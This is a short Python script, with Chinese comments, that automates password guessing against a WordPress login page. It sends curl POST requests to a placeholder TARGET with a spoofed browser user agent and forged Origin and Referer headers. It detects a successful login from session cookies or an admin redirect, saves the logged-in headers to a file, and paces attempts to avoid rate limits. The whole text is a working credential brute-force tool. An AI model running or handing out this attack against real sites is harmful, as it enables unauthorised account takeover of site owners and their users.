import subprocess, re, time
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://TARGET/wp/wp-login.php'      # 如需 HTTP Basic：加 '-u','user:pass'
JAR='/tmp/jar.txt'; BODY='/tmp/body.html'

def curl(*a, timeout=40):
    return subprocess.run(['curl','-sS','-m','25','-A',UA,*a], capture_output=True, text=True, timeout=timeout)

def attempt(user, pwd):
    r=curl('-b',JAR,'-c',JAR,'-D','-','-o',BODY,'-X','POST',BASE,
      '-H','Origin: '+'https://TARGET','-H','Referer: '+BASE,
      '--data-urlencode','log='+user,'--data-urlencode','pwd='+pwd,
      '--data','testcookie=1&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F')
    hdr=r.stdout
    body=open(BODY,encoding='utf-8',errors='ignore').read()
    loc=re.search(r'(?im)^location: (.+)$',hdr)
    err=re.search(r'<div id="login_error">(.*?)</div>',body,re.S)
    msg=re.sub(r'<[^>]+>','',err.group(1)).strip() if err else ''
    ok=('wordpress_logged_in' in hdr) or ('wp-admin' in (loc.group(1) if loc else ''))
    return ok, msg, hdr

for pwd in ['PASSWORD_LIST']:
    curl('-c',JAR,'-o','/dev/null',BASE)       # 取 wordpress_test_cookie
    ok,msg,hdr=attempt('USER', pwd)
    print(pwd, 'SUCCESS' if ok else 'fail', msg[:120])
    if ok: open('/tmp/success.txt','w').write(hdr); break
    if 'exceeded' in msg.lower(): print('rate limited, stop'); break
    time.sleep(2)
